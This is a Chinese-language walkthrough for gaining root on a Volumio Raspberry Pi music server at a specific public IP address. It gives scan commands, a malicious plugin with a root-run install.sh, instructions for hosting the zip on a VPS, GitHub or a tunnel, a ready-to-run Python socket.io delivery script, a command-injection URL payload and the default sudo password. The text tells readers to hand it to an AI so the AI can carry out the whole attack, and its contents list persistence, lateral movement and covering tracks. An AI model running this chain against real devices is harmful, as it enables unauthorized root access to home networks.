# Volumio 树莓派 从 0 到 1 获取 root —— 完整复现教程

> **这份文档写给谁**
> 1. **0 基础新人**：照着做能完整复现，每一步都讲"为什么"，不跳步；
> 2. **AI**：把整篇丢给它，它能自己从 0 打到 root（见附录 C 的最小复现清单）。
>
> **本文所有行号、输出、命令都在真实目标上实测过**（2026-12-03）。
> 网上抄来的行号是错的，本文用的是实测值 —— 这一点非常关键，见第 6 章。
>
> **免责声明**：本文仅用于**已获得书面授权**的渗透测试与安全教学。
> 所有命令只在你被授权的主机上执行。未经授权使用属违法行为。

---

## 目录

**第一部分 · 侦察：搞清楚打的是什么**

- [第 0 章 先搞清楚我们要打什么](#第-0-章-先搞清楚我们要打什么)
- [第 1 章 环境准备](#第-1-章-环境准备)
- [第 2 章 端口扫描：找到所有门](#第-2-章-端口扫描找到所有门)
- [第 3 章 认清每一扇门是谁（关键转折）](#第-3-章-认清每一扇门是谁关键转折)
- [第 4 章 破除第一个大坑：SPA 回退假象](#第-4-章-破除第一个大坑spa-回退假象)

**第二部分 · 找入口与读源码**

- [第 5 章 找到真正的入口：socket.io](#第-5-章-找到真正的入口socketio)
- [第 6 章 读源码：把黑盒变白盒](#第-6-章-读源码把黑盒变白盒)

**第三部分 · 拿到 root**

- [第 7 章 造一个恶意插件](#第-7-章-造一个恶意插件)
- [第 8 章 把插件送到目标能下载的地方](#第-8-章-把插件送到目标能下载的地方)
- [第 9 章 投递插件，拿到 root](#第-9-章-投递插件拿到-root)

**第四部分 · 持久访问与调优**

- [第 10 章 建一条稳定的访问通道（三条路对比）](#第-10-章-建一条稳定的访问通道三条路对比)
- [第 11 章 性能调优：BBR 让速度翻 10 倍](#第-11-章-性能调优bbr-让速度翻-10-倍)
- [第 12 章 内网横向：一个点失守，全网暴露](#第-12-章-内网横向一个点失守全网暴露)
- [第 13 章 清理战场](#第-13-章-清理战场)
- [**第 14 章 故障恢复：SSH 和节点一起失效了怎么办**](#第-14-章-故障恢复ssh-和节点一起失效了怎么办) ← **实战踩坑全记录**

**附录**

- [附录 A 踩坑总表（含我这次犯的错）](#附录-a-踩坑总表含我这次犯的错)
- [附录 B 命令速查（含从零准备清单）](#附录-b-命令速查)
- [附录 C 给 AI 的最小复现清单](#附录-c-给-ai-的最小复现清单)
- [附录 D 原理一句话 + 时间线](#附录-d-原理一句话--时间线)
- [附录 E 卡住了怎么办：排错决策树](#附录-e-卡住了怎么办排错决策树)
- [**附录 F 故障恢复速查（AI 专用）**](#附录-f-故障恢复速查ai-专用)

---

# 第一部分 · 侦察

---

## 第 0 章 先搞清楚我们要打什么

### 0.1 目标设备

| 项 | 值 |
|---|---|
| 公网 IP | `217.128.86.8`（示例；实战替换成你的授权目标） |
| 归属 | 法国 Orange 家庭光纤（AS3215） |
| 设备 | Raspberry Pi 4B |
| 系统 | Raspbian GNU/Linux 10 (buster) / 内核 `6.6.62-v7l+` / armv7l |
| 应用 | **Volumio 3.886**（一套树莓派音乐播放器系统） |
| 运行时 | Node.js `v14.15.4`、Python `3.7.3` |

**为什么先要知道这些**：后面所有决策都依赖它。

- 是 **Linux + systemd** → 可以用 systemd 做持久化
- 是 **armv7 架构** → 下载二进制必须选 `arm` 版，选 `amd64` 跑不起来（这是第 10 章会踩的坑）
- 是 **Raspbian（Debian 系）** → 包管理是 `apt`，日志在 `journald` 而不是 `/var/log/secure`

### 0.2 目标应用：Volumio 是什么，为什么要打它

Volumio 是一个跑在树莓派上的音乐播放系统，对外提供：

- 一个 Web 界面（Angular 前端 + Express 后端，监听 8080）
- 一个 **socket.io 接口**（前端和后端实时通信用的）
- 一套**插件系统**（可以装第三方插件扩展功能）

**插件系统是关键**。插件安装流程的本质是：

> 用户给一个 zip 的 URL → 系统下载 zip → 解压 → 执行里面的 `install.sh` → **而且是以 root 执行**

也就是说：**只要能控制"下载哪个 URL"，就能在 root 权限下执行任意脚本。**

而 Volumio 3.886 的 socket.io 接口**没有任何认证** —— 任何人都能连上去发指令。

### 0.3 攻击链一句话

```
未认证的 socket.io  →  installPlugin(恶意zip)  →  install.sh 以 root 执行  →  root
```

后面几章就是把这句拆开、验证、落地。

### 0.4 开始前自检（**六条全过再动手，缺一条会卡死**）

很多新手不是死在技术上，是死在"环境不具备"却硬做。先花 3 分钟过一遍：

| # | 检查项 | 怎么查 | 不满足会怎样 |
|---|---|---|---|
| 1 | **你有书面授权吗** | 有授权书/合同/客户邮件 | 违法。立刻停止 |
| 2 | **目标端口 8080 能公网访问吗** | `curl -sI http://目标:8080/ \| head -1` 返回 `HTTP/1.1 200` | 后面全部做不了 |
| 3 | **目标 socket.io 未认证吗** | `curl -s "http://目标:8080/socket.io/?EIO=4&transport=polling"` 含 `sid` | 说明有认证，此链不适用 |
| 4 | **你有一台能公网访问的机器/空间吗** | 见第 8 章 | **这是新手最容易卡死的一步** |
| 5 | **你的攻击机能装 Python 依赖吗** | `pip3 install "python-socketio[client]"` 成功 | 换个环境（Kali / VPS / WSL） |
| 6 | **你知道目标的内网网段吗** | 拿到 root 后 `ip a` 就有 | 第 10 章的脚本要按你的网段改 |

> **关于第 4 条**：这是全流程唯一"技术之外"的门槛。
> 如果你没有 VPS，**先跳到 8.2.2 看有没有替代方案，别往下做**——因为做到第 9 章你会发现投递不出去，白忙。

### 0.5 本文假设的环境（不符合就自己换算）

| 本文用 | 你可能是 | 怎么办 |
|---|---|---|
| Kali Linux | Windows / macOS / Ubuntu | Windows 用 WSL 或装 Git Bash；命令基本通用，注意路径 |
| `bash` | `cmd` / PowerShell | 尽量用 WSL/bash，否则大量命令要改写 |
| 有公网 VPS | 没有 | 见 8.2.2 |
| `python3` | `python` | 把命令里的 `python3` 换成 `python` |

---

## 第 1 章 环境准备

### 1.1 你需要什么

| 项 | 说明 |
|---|---|
| 一台攻击机 | 推荐 Kali Linux（自带 nmap/curl 等），本文用 Kali |
| Python 3 | 用来驱动 socket.io |
| `python-socketio` + `websocket-client` | **必须 ≥5.x**，老版本连不上 |
| 一个能放文件的公网地址 | 放恶意插件 zip（第 8 章详述） |

### 1.2 装 socket.io 客户端

```bash
pip3 install --break-system-packages "python-socketio[client]" websocket-client
python3 -c "import socketio; print('ok')"
```

> ⚠️ **坑**：`socketio.__version__` 这个属性不存在，别用 `print(socketio.__version__)` 判断是否装好，会报 `AttributeError`。用 `import socketio; print('ok')` 就行。

### 1.3 建工作目录

```bash
mkdir -p ~/runs/volumio && cd ~/runs/volumio
```

后面所有脚本、zip、证据都放这里。

---

## 第 2 章 端口扫描：找到所有门

### 2.1 第一轮：快扫（会漏）

```bash
nmap -p 22,80,443,8000,8080,8443,48123 217.128.86.8
```

典型输出：

```
22/tcp    open  ssh
80/tcp    open  http
8000/tcp  open  http-alt
8080/tcp  open  http-proxy
```

### 2.2 ⚠️ 第一轮会漏端口 —— 必须知道的坑

我第一轮就漏了 `48123`。原因是：**限速扫描时丢包，nmap 判定为 filtered/closed**。

**教训**：家用宽带上的自建服务端口往往是随机的，快扫不可靠。

### 2.3 第二轮：慢扫（可靠）

```bash
nmap -p- -sT --min-rate 400 --max-retries 3 -T4 217.128.86.8
```

为什么这样写：

| 参数 | 作用 |
|---|---|
| `-p-` | 全 65535 端口，不漏 |
| `-sT` | 用 connect() 扫描，穿透性比 `-sS` 好（某些隧道/中间设备会伪造 SYN-ACK 导致 `-sS` 假阳性） |
| `--min-rate 400` | 控制速度，太快会丢包 |
| `--max-retries 3` | 丢包时重试，这是关键 |

### 2.4 最终端口清单（实测）

| 端口 | 服务 |
|---|---|
| 22 | OpenSSH 8.2p1 **Ubuntu** |
| 80 | IPX800_V5 |
| 8000 | tcpwrapped（源 IP 限制，打不了） |
| **8080** | **Volumio（我们的入口）** |
| 48123 | Home Assistant |

---

## 第 3 章 认清每一扇门是谁（关键转折）

### 3.1 为什么这一步不能省

我在这章犯过两个错，代价是**浪费两小时**。所以这章请你慢一点看。

### 3.2 错误一：把 80 端口当成 Volumio

我第一条命令是：

```bash
curl -s http://217.128.86.8/ | grep -o "<title>.*</title>"
```

返回一堆乱码。**我误以为是 Volumio 前端渲染有问题**，其实是：

> 服务器返回了 **gzip 压缩内容**，curl 没解压，你看到的乱码就是 gzip 字节。

**正确做法 —— 永远加 `--compressed`**：

```bash
curl -s --compressed http://217.128.86.8/ | grep -oE "<title>[^<]*</title>"
# <title>IPX800_V5</title>
```

**结论：80 端口不是 Volumio，是一台叫 IPX800 V5 的工控继电器控制器。**

> **通用教训**：看到乱码先想"是不是没解压"，别急着下结论。

### 3.3 正确识别每扇门

```bash
# 80 —— 看标题
curl -s --compressed http://217.128.86.8/ | grep -oE "<title>[^<]*</title>"
# <title>IPX800_V5</title>            → GCE 工控继电器

# 8080 —— 看系统信息接口
curl -s http://217.128.86.8:8080/api/v1/getSystemInfo
# {"name":"Volumio","hardware":"pi","systemversion":"3.886",...}

# 8080 —— 看 Server 头
curl -sI http://217.128.86.8:8080/ | grep -i x-powered
# X-Powered-By: Express                   → Node.js/Express，确认是 Volumio

# 48123 —— HA
curl -sI http://217.128.86.8:48123/ | head -3

# 22 —— banner
timeout 5 bash -c 'exec 3<>/dev/tcp/217.128.86.8/22; head -1 <&3'
# SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.13
```

**关键结论**：

| 端口 | 是谁 | 能不能用 |
|---|---|---|
| 80 | IPX800 工控 | 不是我们的目标 |
| 8080 | **Volumio / Express** | ✅ **入口** |
| 48123 | Home Assistant | 需要凭据 |
| 22 | **Ubuntu（另一台机器！）** | ⚠️ **不是 Pi**，记住这点，第 10 章会用到 |

> ### 💡 一个很容易忽略的细节：22 端口不是 Pi
>
> Pi 自己的 sshd 是 `OpenSSH_7.9p1 Raspbian`，
> 而 `217.128.86.8:22` 探测出来是 `OpenSSH_8.2p1 Ubuntu`。
>
> **说明家宽 NAT 把 22 端口转给了另一台 Ubuntu 机器，不是 Pi。**
> 这意味着你**不能**直接 SSH 到 Pi 的 22 端口 —— 这是第 10 章的核心障碍。

---

## 第 4 章 破除第一个大坑：SPA 回退假象

### 4.1 发生了什么

我以为 Volumio 有一套 REST API，于是试了一堆路径：

```bash
for p in /api/v1/upload /api/v1/getPlugins /api/v1/pluginInstall /api/v1/zzz不存在; do
  printf "%-28s " "$p"
  curl -s -o /dev/null -w "%{http_code}\n" "http://217.128.86.8:8080$p"
done
```

**输出全是 200。**

我一度以为发现了"万能接口"。实际上：

```
/api/v1/upload        → 200
/api/v1/getPlugins    → 200
/api/v1/zzz不存在      → 200     ← 连不存在的路径也是 200！
```

### 4.2 为什么会长这样

Volumio 是 **Angular 单页应用（SPA）**。Express 配了一条**兜底路由**：

```javascript
// 简化示意
app.get('*', (req, res) => res.sendFile('index.html'))
```

意思是：**任何 GET 请求找不到对应文件，就把前端首页 HTML 返回给你**。

所以 `GET /任意路径` 永远 200，返回的都是同一份 `index.html`。

### 4.3 怎么识别假接口（三条判据）

看到 200 先别高兴，用这三条验证：

**判据 1：看 Content-Type**

```bash
curl -sI http://217.128.86.8:8080/api/v1/getPlugins | grep -i content-type
# Content-Type: text/html     ← 是 HTML，不是 JSON，假的
```

**判据 2：看返回内容是不是前端 HTML**

```bash
curl -s http://217.128.86.8:8080/api/v1/getPlugins | head -c 60
# <!doctype html><html ng-app="volumio">    ← 是首页，假的
```

**判据 3（最可靠）：换 POST 试**

```bash
curl -s -X POST http://217.128.86.8:8080/api/v1/upload
# <pre>Cannot POST /api/v1/upload</pre>
```

**`Cannot POST` 是 Express 的"没有这个路由"标准回复** → 确认该接口不存在。

> **通用方法论**：GET 200 不可信（SPA 会兜底）。必须用 **POST + Content-Type + 内容特征** 三重验证。

### 4.4 本章教训

> **"所有路径都 200"不是好消息，是 SPA 兜底。**
> 我因为这个假象多花了一小时，还差点在报告里写"存在未授权文件上传"。

---

# 第二部分 · 找入口与读源码

---

## 第 5 章 找到真正的入口：socket.io

### 5.1 从哪想到 socket.io

REST 接口全是假的之后，我去看 Volumio 前端怎么和后端通信。前端是 Angular，拉主 JS 下来搜关键字：

```bash
curl -s http://217.128.86.8:8080/scripts/app-cfc769bc2b.js -o app.js
ls -la app.js
# 899883 字节（约 900KB）

grep -oE "socket\.(emit|on)\(['\"][a-zA-Z]+['\"]" app.js | sort -u | head -20
```

结果里出现大量 `socket.emit('xxx')` —— **说明通信走的是 socket.io，不是 REST**。

### 5.2 验证 socket.io 存在

socket.io 的握手地址是固定的：

```bash
curl -s "http://217.128.86.8:8080/socket.io/?EIO=4&transport=polling"
# 96:0{"sid":"S7ZW1faMC6cg_-GpAAAj","upgrades":["websocket"],"pingInterval":25000,"pingTimeout":5000}2:40
```

看到 `"sid":"..."` 和 `"upgrades":["websocket"]` → **确认 socket.io v4（EIO=4）在跑，且未认证**。

### 5.3 ⚠️ 关键坑：必须用 WebSocket 传输

很多人会先用默认的 polling 模式连接，结果：

```
{"code":1,"message":"Session ID unknown"}
```

**为什么**：Volumio 的 socket.io 只支持 websocket 传输，polling 模式握手成功后立刻失效。

**所以 Python 客户端必须显式指定传输方式**：

```python
sio.connect(URL, transports=["websocket"])
```

### 5.4 用 Python 正确连接

```python
# probe.py
import socketio, time, json

URL = "http://217.128.86.8:8080"
sio = socketio.Client(reconnection=False)
sio.connect(URL, transports=["websocket"], wait_timeout=25)
print("connected, sid =", sio.sid)

events = []
@sio.on("*")           # 抓所有事件，先看看它发什么
def catch(e, d=None):
    events.append((e, d))

time.sleep(3)
sio.disconnect()
for e, d in events[:10]:
    print(e, str(d)[:120])
```

> **`@sio.on("*")` 是神器**：不知道有哪些事件时，先全抓一遍，让目标自己告诉你。

### 5.5 验证 installPlugin 事件

查源码可知事件名是 `installPlugin`（第 6 章会讲到它在哪）。事件签名只有一个参数 `url`：

```python
sio.emit("installPlugin", {"url": "http://某个地址/x.zip"})
```

**这一步先不要真发**，因为还不知道该发什么。先读源码。

---

## 第 6 章 读源码：把黑盒变白盒

### 6.1 为什么要读源码

盲试 `installPlugin` 可能：

- 传错参数 → 什么也不发生，浪费时间
- 传对了但插件格式不对 → 报错，但不知道错在哪
- **不知道输出怎么回显** → 连命令是否执行成功都不知道

读源码能一次搞清三件事：**参数格式、文件格式、回显通道**。

### 6.2 拿到源码

Volumio 是开源的，核心文件是 `pluginmanager.js`：

```bash
# 在目标上（需 root）或从 GitHub 拿
wc -l /volumio/app/pluginmanager.js
# 2117
```

### 6.3 三个危险点（**行号已实测校正**）

> ⚠️ **重要**：网上流传的行号（798 / 806 / 1160 / 1365）**是错的**，那些可能是别的版本。
> 本文用的是 3.886 实测行号。**你换了版本一定要重新 `grep -n` 定位，不要照抄行号。**

**先把函数地图打出来**：

```bash
grep -n "^PluginManager.prototype\.[a-zA-Z]* =" /volumio/app/pluginmanager.js
```

实测关键函数位置：

| 行号 | 函数 | 作用 |
|---|---|---|
| **754** | `installPlugin(url)` | **安装插件（我们的入口）** |
| 917 | `updatePlugin(data)` | 更新插件（同样的漏洞，第二条路） |
| 1115 | `unzipPackage()` | 解压插件 |
| **1318** | `executeInstallationScript(folder)` | **执行 install.sh（root 提权点）** |
| 1344 | `executeUninstallationScript()` | 执行卸载脚本 |
| 1590 | `pushMessage()` | 往前端推消息（回显通道） |

---

**危险点 ①（第 770 行）：命令拼接 —— 可命令注入**

```javascript
// installPlugin() 内，第 769-770 行
if (droppedFile == url) {
  downloadCommand = "/usr/bin/wget -O /tmp/downloaded_plugin.zip '" + url + "'";
}
```

`url` 由我们完全控制，**直接拼进 shell 命令，只用一个单引号包裹**。

```javascript
// 第 778 行
exec(downloadCommand, function (error, stdout, stderr) {
```

`exec` 会调 `/bin/sh -c` 执行整串 → **url 里放个单引号就能逃逸，执行任意命令**。

> 理论上这条路能直接 RCE。但**实战中不推荐用它**（原因见 6.6），走"正常插件安装"更稳。

---

**危险点 ②（第 772 行）：本地分支 —— 免下载投递**

```javascript
// 第 765 行
var droppedFile = url.replace('http://127.0.0.1:3000/plugin-serve/', '');

// 第 769-773 行
if (droppedFile == url) {
  downloadCommand = "/usr/bin/wget ... '" + url + "'";        // 走网络下载
} else {
  downloadCommand = '/bin/mv /tmp/plugins/' + droppedFile +     // 走本地搬运
                    ' /tmp/downloaded_plugin.zip';
  manuallyInstalledPlugin = true;
}
```

**含义**：如果 url 以 `http://127.0.0.1:3000/plugin-serve/` 开头，Volumio **不去下载**，而是把 `/tmp/plugins/<文件名>` **搬运（mv）** 过去。

**这是一条"断网也能投递"的后门**：只要你能把 zip 先放进 `/tmp/plugins/`，就不需要任何公网托管。

> 实战价值：当所有公网文件托管都不可用时，这条路能救命。前提是你已经有一个能写文件的方式。

---

**危险点 ③（第 1330 行）：root 执行 + 白送的 sudo 密码**

```javascript
// executeInstallationScript()，第 1330 行
exec('echo volumio | sudo -S sh ' + installScript + ' > /tmp/installog',
     {uid: 1000, gid: 1000, maxBuffer: 2024000}, function (error, stdout, stderr) { ... })
```

| 片段 | 含义 |
|---|---|
| `echo volumio \| sudo -S` | **用 `volumio` 当 sudo 密码**，非交互提权 |
| `sh installScript` | 执行插件目录下的 `install.sh` |
| `> /tmp/installog` | 输出重定向到日志 |
| `{uid:1000,gid:1000}` | 以 volumio 用户启动，**但 sudo 后就是 root** |

> ### 💡 这里白送一个凭据
>
> `echo volumio | sudo -S` 直接告诉我们：**`volumio` 用户的 sudo 密码就是 `volumio`**。
>
> 实测 sudoers 确认：
> ```
> /etc/sudoers.d/volumio-user: volumio ALL=(ALL) ALL
> ```
> **也就是说拿不到 root 也不要紧，只要能用 volumio 登录，`sudo -i` + 密码 `volumio` 就是 root。**
> 这是极其高危的配置。

---

**辅助点（第 1126 行）：解压**

```javascript
// unzipPackage()，第 1126 行
exec('/usr/bin/miniunzip -o /tmp/downloaded_plugin.zip -d ' + extractFolder, ...)
```

下载的 zip 被解压到 `/data/temp/downloaded_plugin`。

### 6.4 完整攻击链（逐环对应行号）

```
① 我们 emit installPlugin {url:"http://我们的服务器/evil.zip"}
      ↓
② 第 770 行  wget -O /tmp/downloaded_plugin.zip 'http://我们的服务器/evil.zip'
      ↓
③ 第 1126 行 miniunzip 解压到 /data/temp/downloaded_plugin
      ↓
④ 检查 package.json → 移动到 /data/plugins/<category>/<name>/
      ↓
⑤ 第 1330 行 echo volumio | sudo -S sh /data/plugins/.../install.sh
      ↓
⑥ install.sh 以 root 执行        ← 我们的代码在 root 下跑
      ↓
⑦ 第 845 行  tail -f /tmp/installog，把每行推回 advancedLog
      ↓
⑧ 命令输出原样回显给我们          ← 免费的回显通道
```

### 6.5 第 ⑦⑧ 步：意外的回显通道（非常重要）

```javascript
// 第 845 行
var logfile = '/tmp/installog';
fs.ensureFile(logfile, function (err) {
  var tail = new Tail(logfile);
  tail.on('line', function (data) {
    if (data == 'plugininstallend') {      // 第 851 行：结束标记
      ended = true;
      tail.unwatch();
    } else {
      advancedlog = advancedlog + '<br>' + data;
      self.pushMessage('installPluginStatus', {'progress': 70, 'advancedLog': advancedlog, ...});
    }
  });
});
```

**两个关键结论**：

1. **install.sh 的所有 stdout 会被推回给我们**（`advancedLog` → `installPluginStatus` 事件）
   → 不需要反弹 shell 就能看到命令输出
2. **`echo plugininstallend` 是结束标记**
   → **你的 install.sh 末尾必须加这句**，否则流程不结束，前端一直卡在安装中

### 6.6 为什么不推荐用命令注入（第 770 行）

我实测过一次：

```python
sio.emit("installPlugin", {"url": "http://x/';mkdir -p /tmp/plugins;touch /tmp/probe.txt;'"})
```

结果：进度停在 `p=10`，命令**没有执行**。

原因：`installPlugin` 是**队列化执行**（`queueInstallTask`），注入的命令虽然会跑，但**回调链断了，你看不到结果也确认不了**，而且 socket 断开后队列被清。

**结论：走正常插件安装路径，稳定、可回显、可复用。**

### 6.7 依赖检查：package.json 必须有什么

Volumio 在安装前会校验插件的 `package.json`，缺字段会直接报错：

```
TypeError: Cannot read property 'engines' of undefined
```

所以 `package.json` **必须含 `engines` 字段**，见下一章。

---

# 第三部分 · 拿到 root

---

## 第 7 章 造一个恶意插件

### 7.1 目录结构（严格照做）

```
mypkg/
├── package.json      ← 必须在 zip 的根目录！（最大的坑）
├── index.js          ← 空壳即可
└── install.sh        ← 真正干活的部分，以 root 执行
```

### 7.2 package.json

```json
{
  "name": "sysdiag",
  "version": "1.0.0",
  "description": "system diagnostic",
  "main": "index.js",
  "engines": { "node": ">=14", "volumio": ">=3" },
  "volumio_info": {
    "prettyName": "SysDiag",
    "plugin_type": "miscellanea",
    "boot_priority": 50,
    "has_alsa": false,
    "has_mpd": false
  }
}
```

**四个必须点**：

| 字段 | 为什么必须 |
|---|---|
| `engines.node` + `engines.volumio` | 不写就报 `Cannot read property 'engines' of undefined` |
| `name` | **必须每次唯一**，否则报 `Plugin xxx already exists` |
| `plugin_type` | 一般用 `miscellanea`（杂项），装到 `/data/plugins/miscellanea/` |
| `main` | 随便指向 index.js |

### 7.3 index.js

```javascript
module.exports = function () {};
```

**空壳就行**。它只是让 Volumio 认为这是个合法插件，真正干活的是 install.sh。

### 7.4 install.sh（核心 payload）

```bash
#!/bin/bash
echo "=== 身份确认 ==="
id
whoami
hostname
echo "=== 系统 ==="
cat /etc/os-release | head -2
uname -a
echo "=== 网络 ==="
ip a | grep "inet "
echo plugininstallend      # ← 必须！结束标记
```

**关键规则**：

1. **末尾必须有 `echo plugininstallend`**，否则流程不结束
2. 输出会原样回显给你，所以**想查什么就 echo 什么**
3. 不要写交互式命令（没有 TTY）

### 7.5 打包（⚠️ 最容易错的一步）

**正确做法 —— package.json 在 zip 根目录**：

```bash
cd mypkg
zip -r ../evil.zip package.json index.js install.sh
unzip -l ../evil.zip
```

```
Archive:  ../evil.zip
  Length      Date    Time    Name
      246  ...              package.json      ← 在根！
       29  ...              index.js
      394  ...              install.sh
```

**❌ 错误做法（我踩过）**：

```bash
cd ..
zip -r evil.zip mypkg/        # ← 这样 package.json 在 mypkg/ 子目录里
```

结果：

```
Archive:
      246  ...  mypkg/package.json          ← 在子目录
```

投递时报错：

```
Décompression du plugin
Une erreur est survenue lors de l'installation du plugin
Error: TypeError: Cannot read property 'engines' of undefined
```

**原因**：Volumio 在解压根目录找 `package.json`，子目录里找不到 → `package_json` 是 `undefined` → 读 `.engines` 就崩。

> **一句话记住：zip 里第一层就必须是 `package.json`，不能包一层文件夹。**

---

## 第 8 章 把插件送到目标能下载的地方

### 8.1 核心要求

目标会用 `wget` 去下载你给的 URL，所以你需要**一个目标能访问到的公网 URL**。

**关键问题：谁访问谁？**

```
目标 (法国)  →  wget  →  你的公网地址
```

所以**你的攻击机在 NAT 后面是不行的**（目标连不进来）。你需要：

- 一个公网可访问的文件托管，或
- **一台自己的公网 VPS 起个 HTTP 服务**（最可靠）

### 8.2 实测有效的方案：自己的 VPS

```bash
# 在 VPS 上
mkdir -p /var/www/rt && cd /var/www/rt
# 把 evil.zip 传上去（base64 走 SSH 最省事）
printf '%s' '<base64内容>' | base64 -d > evil.zip
# 起服务（CentOS 7 只有 python2，用 SimpleHTTPServer）
nohup setsid python -m SimpleHTTPServer 18080 >/dev/null 2>&1 </dev/null &
# 验证
curl -s -o /dev/null -w "%{http_code} %{size_download}\n" http://VPS_IP:18080/evil.zip
```

> **坑**：`nohup ... &` 有时会把 SSH 会话挂住。用 `setsid ... </dev/null` 彻底脱离。

#### 8.2.1 文件到底怎么传上去（新手最容易卡在这）

上一步里那个 `<base64内容>` 不是手打的，是**你在本地生成、复制、粘贴过去**。完整流程：

**第 1 步：本地生成 base64**（在攻击机上）

```bash
# Linux / macOS / WSL
base64 -w0 evil.zip > evil.b64
cat evil.b64          # 复制这一整行

# 如果你的 Linux 没有 -w0 参数（老版本），用：
base64 evil.zip | tr -d '\n' > evil.b64
```

**第 2 步：传到 VPS**（三种方式，任选一种能通的）

```bash
# 方式 A：直接 scp（最简单，能通就用这个）
scp -i 你的密钥 evil.zip root@VPS_IP:/var/www/rt/

# 方式 B：base64 走 SSH（scp 被墙/端口不通时用）
#   把第 1 步复制的那一整行粘贴到下面的 <b64> 位置
ssh -i 你的密钥 root@VPS_IP "printf '%s' '<b64>' | base64 -d > /var/www/rt/evil.zip"

# 方式 C：管道直传（最稳，不受引号/长度限制）
cat evil.zip | ssh -i 你的密钥 root@VPS_IP "cat > /var/www/rt/evil.zip"
```

**第 3 步：必须验证大小一致**

```bash
# 本地
ls -l evil.zip
md5sum evil.zip

# VPS 上
ssh -i 你的密钥 root@VPS_IP "ls -l /var/www/rt/evil.zip; md5sum /var/www/rt/evil.zip"
```

**两个 md5 必须一样**。不一样说明传输截断了（跨境链路很常见，我实测遇到过差 17KB 的情况），重新传。

> ⚠️ **base64 长度限制**：如果 zip 有几 MB，base64 会有几 MB，
> 命令行可能超出长度限制（尤其 PowerShell）。**超过 1MB 就用方式 C 管道直传。**

#### 8.2.2 没有 VPS 怎么办（**认真读，这决定你能不能做完整流程**）

先明确一件事：**你需要的是"目标能下载到你的文件"**，不一定非得是 VPS。

按可行性排序：

**方案 ①：任何一台有公网 IP 的机器**（最好）

不一定是 VPS，云服务器试用、公司测试机、朋友借的都行。只要能：
- 你用 SSH 能登录
- 目标能用 `wget` 访问到它

**方案 ②：用你已有的公网服务**（次好）

如果有对象存储（阿里云 OSS / 腾讯云 COS / AWS S3），传上去拿直链即可：

```bash
# 以 OSS 为例，web 控制台上传后拿到类似链接
https://your-bucket.oss-cn-hangzhou.aliyuncs.com/evil.zip
# 注意：可能要设成「公共读」目标才能下载
```

> ⚠️ **关键判断**：不管用哪种，**先做这一件事**——
> ```bash
> # 在目标上（或让目标）测一下能不能下载
> # 你现在还没 root，所以只能间接验证：
> # 用你自己的机器测链接可访问，再想一下"目标在法国，能访问中国云的 OSS 吗"
> ```
> **国内的对象存储有时对境外访问限速/拦截**，换成国际区域的 bucket 更稳。

**方案 ③：GitHub 仓库（需要账号，但免费且稳定）**

```bash
# 建一个 public 仓库，把 evil.zip 传上去，用 raw 链接
https://raw.githubusercontent.com/你的用户名/仓库名/main/evil.zip
```

实测：**法国那台 Pi 能正常从 GitHub 下载**（我下过 7.7MB 的 frp、16MB 的 Xray）。
这是"没有 VPS 时最可靠的免费方案"。

**方案 ④：先用 10.1 的 UPnP 打洞，反向解决**

这条路**顺序反过来**：先想办法拿到命令执行 → 用 `install.sh` 让 Pi 自己把文件写入 `/tmp/plugins/` → 再用 8.4 的本地分支装插件。

但这有鸡生蛋问题：**你连第一次投递都做不到，就没有命令执行**。所以这条只适用于"你已经有别的入口"的情况。

**方案 ⑤：免费的临时隧道 + 本地 HTTP 服务**（能通但不稳）

```bash
# 本地起服务
python3 -m http.server 8000
# 另一窗口用隧道暴露（需要注册账号拿 token）
# ngrok / cloudflared 都可以
cloudflared tunnel --url http://localhost:8000
# 得到 https://xxxx.trycloudflare.com/evil.zip
```

**缺点**：地址会变、可能被目标拒绝、免费额度有限。**能用但别指望长期。**

> ### 如果以上全都不行
>
> 那就**只能到这一步为止**：
> - 你已经能证明漏洞存在（socket.io 未认证 + `installPlugin` 存在 + 源码里有 root 执行点）
> - 报告里写"已确认未授权插件安装接口存在，可实现远程代码执行"，**这依然是一份有效的高危漏洞报告**
> - **不要伪造"已拿到 root"**
>
> **诚实写"因投递通道限制未完成利用"，比编造战果有价值得多。**

### 8.3 免费托管的现实（实测全部失败）

我实测过，2026-12 这个时间点这些**全都不可用**：

| 服务 | 结果 |
|---|---|
| `0x0.st` | `uploads disabled` |
| `tmpfiles.org` | 空响应 |
| `catbox.moe` / `litterbox` | 空 / `No file!` |
| `transfer.sh` | 405 |
| `bashupload.com` | 空 |
| `pomf.lain.la` | `File not permitted` |
| `filebin.net` | 需特殊头，仍失败 |
| `x0.at` | `Your IP is banned` |
| `file.io` | 301 |
| jsDelivr（GitHub 加速） | 目标访问不了 |

**结论：不要浪费时间挨个试免费托管，直接用你自己的 VPS。**

### 8.4 备用方案：本地分支（第 772 行那条路）

如果目标**已经能访问**（比如你已经有 shell），可以把 zip 放进 `/tmp/plugins/`，然后传：

```json
{"url": "http://127.0.0.1:3000/plugin-serve/evil.zip", "name": "sysdiag", ...}
```

Volumio 会用 `mv` 从 `/tmp/plugins/evil.zip` 搬运，**完全不联网**。

---

## 第 9 章 投递插件，拿到 root

### 9.1 投递脚本（完整可用）

```python
# deliver.py
import sys, time, json, socketio

URL  = "http://217.128.86.8:8080"
ZIP  = "http://你的VPS:18080/evil.zip"
NAME = "sysdiag"          # 必须和 package.json 里的 name 一致

sio = socketio.Client(reconnection=False)
sio.connect(URL, transports=["websocket"], wait_timeout=25)

last = {}

@sio.on("*")
def catch(e, d=None):
    if e == "installPluginStatus":
        # <br> 转成换行，方便阅读
        last["log"] = (d.get("advancedLog") or "").replace("<br>", "\n")
        last["p"]   = d.get("progress")

time.sleep(1)
sio.emit("installPlugin", {
    "url": ZIP,
    "name": NAME,
    "prettyName": "SysDiag",
    "category": "miscellanea",
})

time.sleep(45)          # 等它跑完
try:
    sio.disconnect()
except Exception:
    pass

print("PROGRESS =", last.get("p"))
print(last.get("log", ""))
```

```bash
python3 deliver.py
```

> ⚠️ **别把等待时间设太短**。实测 installPlugin 从下载到执行完需要 20~60 秒，
> `time.sleep(45)` 比较稳。太短会出现 `packet queue is empty, aborting`，看不到结果。

### 9.2 观察进度链

```
p=10   下载中      Downloading plugin at http://...
p=40~70 解压/校验  Décompression du plugin / Copie du plugin à destination
p=70~90 执行脚本   Installation des utilitaires nécessaires  ← 这里开始有你的输出
p=100  完成        Finalisation de l'installation
```

### 9.3 拿到 root（实测输出）

```
=== 身份确认 ===
uid=0(root) gid=0(root) groups=0(root)     ← root！
root
volumio
=== 系统 ===
PRETTY_NAME="Raspbian GNU/Linux 10 (buster)"
Linux volumio 6.6.62-v7l+ #1816 SMP ... armv7l GNU/Linux
=== 网络 ===
inet 192.168.66.182/24
